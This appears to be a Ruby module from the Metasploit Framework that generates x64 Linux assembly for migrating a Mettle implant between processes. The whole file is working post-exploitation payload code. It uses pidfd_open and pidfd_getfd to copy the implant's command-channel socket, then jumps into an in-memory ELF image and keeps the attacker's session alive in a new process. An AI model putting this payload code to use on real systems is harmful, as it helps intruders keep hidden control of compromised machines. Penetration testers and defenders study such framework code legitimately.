# -*- coding: binary -*-
# frozen_string_literal: true

require 'rex/elfparsey'

module Msf
  # Payload that supports socket-preserving migrations on x64.
  module Payload::Linux::X64::MigrateTcp
    include Msf::Payload::Linux::X64::Migrate

    #
    # Duplicates the source Mettle transport and starts a Mettle process image.
    # @param opts [Hash] Options containing the ELF process image in :payload
    # @return [String] Assembly for the child process
    #
    def generate_migrate(opts = {})
      entry_offset = elf_entry_point(opts.fetch(:payload))

      %(
      mov r12, [rsp + 24]        ; migration pipe descriptors
      pop rdi                    ; source Mettle pid
      xor esi, esi
      mov eax, 434               ; pidfd_open(pid, 0)
      syscall
      test eax, eax
      js migrate_failed

      pop rsi                    ; source transport fd
      mov rdi, rax               ; source Mettle pidfd
      xor edx, edx
      mov eax, 438               ; pidfd_getfd(pidfd, fd, 0)
      syscall
      test eax, eax
      js migrate_failed

      mov r13, rax               ; duplicated transport fd
      mov eax, 3                 ; close source Mettle pidfd
      syscall
      mov rdi, r13
      pop rsi                    ; process image address
      pop r12                    ; migration pipe descriptors

      and rsp, -16
      sub rsp, 8                 ; align the argc=3 initial stack
      mov eax, 0x6d              ; argv[0] = "m"
      push rax
      mov rcx, rsp

      xor ebx, ebx
      push rbx                   ; AT_NULL value
      push rbx                   ; AT_NULL type
      push rsi                   ; AT_BASE value
      push 7                     ; AT_BASE type
      push rbx                   ; envp terminator
      push rbx                   ; argv terminator
      push r12                   ; argv[2] = migration pipe descriptors
      push rdi                   ; argv[1] = transport fd
      push rcx                   ; argv[0]
      push 3                     ; argc

      add rsi, #{entry_offset}
      jmp rsi

    migrate_failed:
      neg eax                    ; report the failed syscall's errno
      sub rsp, 8
      mov dword [rsp], eax
      mov edi, dword [r12]       ; readiness pipe
      mov rsi, rsp
      mov edx, 4
      mov eax, 1                 ; write(ready_fd, &errno, 4)
      syscall
      mov eax, 60                ; exit(1)
      mov edi, 1
      syscall
    )
    end

    private

    def elf_entry_point(payload)
      Rex::ElfParsey::Elf.new(Rex::ImageSource::Memory.new(payload)).elf_header.e_entry
    end
  end
end
